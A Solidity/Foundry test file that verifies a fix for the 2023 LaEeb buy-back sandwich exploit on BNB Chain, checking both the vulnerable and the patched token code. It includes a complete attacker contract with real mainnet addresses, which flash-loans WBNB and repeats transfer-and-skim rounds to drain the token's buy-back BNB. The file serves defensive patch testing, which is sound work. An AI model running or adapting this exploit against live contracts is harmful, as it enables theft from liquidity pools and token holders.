// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the LaEeb (BSC, Oct 2023) buy-back sandwich.
//
// The fix (patch/fix.diff): LaEeb._transfer() no longer spends the contract's BNB on a
// 4 BNB buy-back-and-burn whenever a transfer goes to the pair (i.e. on every sell). The
// buy-back becomes buyBackAndBurn(amountOutMin), callable only by `newmarket` (the
// existing executeDo admin), with a minimum output, and it now consumes the BNB it spends
// from AmountCountDeadBNB. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/LaEeb.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-10-LaEeb_exp --match-path test/LaEeb_patch.sol -vv

interface ILaEeb {
    function AmountCountDeadBNB() external view returns (uint256);
    function AmountDeadBNB() external view returns (uint256);
    function newmarket() external view returns (address);
    function buyBackAndBurn(uint256 amountOutMin) external;
}

IERC20 constant WBNB_TOKEN = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IPancakePair constant PAIR = IPancakePair(0x3921E8cb14e2C08DB989FDF88D01220a0C53cC91);
address constant LAEEB = 0xa2B8A15A07385EA933088c6bcBB38B84c1051a58;
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IDPPOracle constant DPP = IDPPOracle(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The DeFiHackLabs attack from test/LaEeb_exp.sol, moved into its own contract so it can
/// run against both versions. `probe` skips only the flash loan and the repayment, so the
/// patched run can report what the final dump would return.
contract LaEebAttacker {
    uint256 public dumpProceeds;

    function attack() external {
        DPP.flashLoan(8.6 ether, 0, address(this), abi.encode("Attack"));
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) external {
        _steps();
        WBNB_TOKEN.transfer(msg.sender, baseAmount);
    }

    function probe() external {
        _steps();
    }

    function _steps() internal {
        _swap(address(WBNB_TOKEN), LAEEB, 8.6 ether);
        uint256 i = 0;
        while (i < 10) {
            IERC20(LAEEB).transfer(address(PAIR), 3_255_594_269_218 ether);
            PAIR.skim(address(this));
            i++;
        }
        _swap(LAEEB, address(WBNB_TOKEN), IERC20(LAEEB).balanceOf(address(this)));
        dumpProceeds = WBNB_TOKEN.balanceOf(address(this));
    }

    function _swap(address a, address b, uint256 amount) internal {
        IERC20(a).approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract LaEebPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa2b8a15a07385ea933088c6bcbb38b84c1051a58.hex";
    // `newmarket` (storage slot 41, set once in the constructor, no setter) is not in the
    // sparse fork dump; this is its on-chain value (eth_call newmarket() on BSC).
    address constant NEWMARKET = 0x90390b8A50fd4dE5390298FfA24D9Bd52aC44B24;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 33_053_187);
        vm.label(LAEEB, "LaEeb");
        vm.label(address(PAIR), "LaEeb/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(LAEEB, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _wbnb(address to, uint256 amount) internal {
        vm.deal(address(this), amount);
        (bool ok,) = address(WBNB_TOKEN).call{value: amount}("");
        require(ok, "wrap");
        WBNB_TOKEN.transfer(to, amount);
    }

    /// Control: on the original code the attack repays 8.6 WBNB and keeps ~1.81 WBNB.
    function test_vulnerable_buybackSandwichProfits() public {
        uint256 laeebBnbBefore = LAEEB.balance;
        LaEebAttacker attacker = new LaEebAttacker();
        attacker.attack();
        uint256 profit = WBNB_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: LaEeb BNB before", laeebBnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: LaEeb BNB after", LAEEB.balance, 18);
        emit log_named_decimal_uint("vulnerable: final dump returned", attacker.dumpProceeds(), 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB after repaying 8.6", profit, 18);
        assertGt(profit, 1.8 ether, "the attack should net ~1.81 WBNB");
    }

    /// The patched token: the same attack cannot repay its flash loan; nothing changes.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB_TOKEN.balanceOf(address(PAIR));
        uint256 laeebBnbBefore = LAEEB.balance;
        LaEebAttacker attacker = new LaEebAttacker();

        // WBNB.transfer(DPP, 8.6 ether) fails: the dump returned less than was borrowed.
        vm.expectRevert(bytes(""));
        attacker.attack();

        assertEq(WBNB_TOKEN.balanceOf(address(attacker)), 0, "attacker keeps nothing");
        assertEq(WBNB_TOKEN.balanceOf(address(PAIR)), pairWbnbBefore, "pool WBNB untouched");
        assertEq(LAEEB.balance, laeebBnbBefore, "buy-back BNB untouched");

        // What the same steps return without the flash-loan wrapper (attacker pre-funded).
        LaEebAttacker probe = new LaEebAttacker();
        _wbnb(address(probe), 8.6 ether);
        probe.probe();
        emit log_named_decimal_uint("patched: final dump returns (8.6 WBNB borrowed)", probe.dumpProceeds(), 18);
        emit log_named_decimal_uint("patched: LaEeb BNB after the steps", LAEEB.balance, 18);
        assertLt(probe.dumpProceeds(), 8.6 ether, "the steps lose money without the buy-back");
        assertGe(LAEEB.balance, laeebBnbBefore, "no BNB spent on a buy-back during the sells");
    }

    /// Honest trading still works: a buy and a sell go through, fees still accrue and are
    /// still auto-sold, but the sell no longer spends the contract's BNB on a buy-back.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        vm.deal(LAEEB, LAEEB.balance + 1 ether); // > 4 BNB on hand: the old code would buy back on this sell
        assertGe(LAEEB.balance, ILaEeb(LAEEB).AmountDeadBNB());
        assertGe(ILaEeb(LAEEB).AmountCountDeadBNB(), ILaEeb(LAEEB).AmountDeadBNB());

        address alice = makeAddr("alice");
        _wbnb(alice, 1 ether);
        address[] memory path = new address[](2);
        vm.startPrank(alice);
        WBNB_TOKEN.approve(address(ROUTER), 1 ether);
        path[0] = address(WBNB_TOKEN);
        path[1] = LAEEB;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, alice, block.timestamp);
        uint256 bag = IERC20(LAEEB).balanceOf(alice);
        assertGt(bag, 0, "buy works");

        uint256 deadBefore = IERC20(LAEEB).balanceOf(DEAD);
        uint256 bnbBefore = LAEEB.balance;
        IERC20(LAEEB).approve(address(ROUTER), bag);
        path[0] = LAEEB;
        path[1] = address(WBNB_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(bag, 0, path, alice, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice sold her bag for WBNB", WBNB_TOKEN.balanceOf(alice), 18);
        emit log_named_decimal_uint("patched: LaEeb BNB before the sell", bnbBefore, 18);
        emit log_named_decimal_uint("patched: LaEeb BNB after the sell", LAEEB.balance, 18);
        assertGt(WBNB_TOKEN.balanceOf(alice), 0.8 ether, "sell works (fees and slippage only)");
        assertLt(IERC20(LAEEB).balanceOf(alice), 10, "whole bag sold (fee-split rounding dust only)");
        assertGe(LAEEB.balance, bnbBefore, "no buy-back spent the contract's BNB during the sell");
        assertEq(IERC20(LAEEB).balanceOf(DEAD), deadBefore, "nothing bought back to the dead wallet");
    }

    /// The buy-back itself still exists, for newmarket only, with a minimum output.
    function test_patched_buyBackAndBurnIsAdminOnly() public {
        _applyPatch();
        vm.store(LAEEB, bytes32(uint256(41)), bytes32(uint256(uint160(NEWMARKET))));
        assertEq(ILaEeb(LAEEB).newmarket(), NEWMARKET);
        vm.deal(LAEEB, LAEEB.balance + 1 ether);

        vm.expectRevert(bytes("failed"));
        ILaEeb(LAEEB).buyBackAndBurn(0);

        uint256 countBefore = ILaEeb(LAEEB).AmountCountDeadBNB();
        uint256 bnbBefore = LAEEB.balance;
        uint256 deadBefore = IERC20(LAEEB).balanceOf(DEAD);

        vm.prank(NEWMARKET);
        vm.expectRevert(); // a minimum output above what 4 BNB buys reverts in the router
        ILaEeb(LAEEB).buyBackAndBurn(type(uint256).max);

        vm.prank(NEWMARKET);
        ILaEeb(LAEEB).buyBackAndBurn(1);
        assertEq(LAEEB.balance, bnbBefore - 4 ether, "4 BNB spent");
        assertEq(ILaEeb(LAEEB).AmountCountDeadBNB(), countBefore - 4 ether, "counter consumed");
        assertGt(IERC20(LAEEB).balanceOf(DEAD), deadBefore, "tokens burned to the dead wallet");
        emit log_named_decimal_uint("patched: LaEeb burned by buyBackAndBurn", IERC20(LAEEB).balanceOf(DEAD) - deadBefore, 18);
    }
}
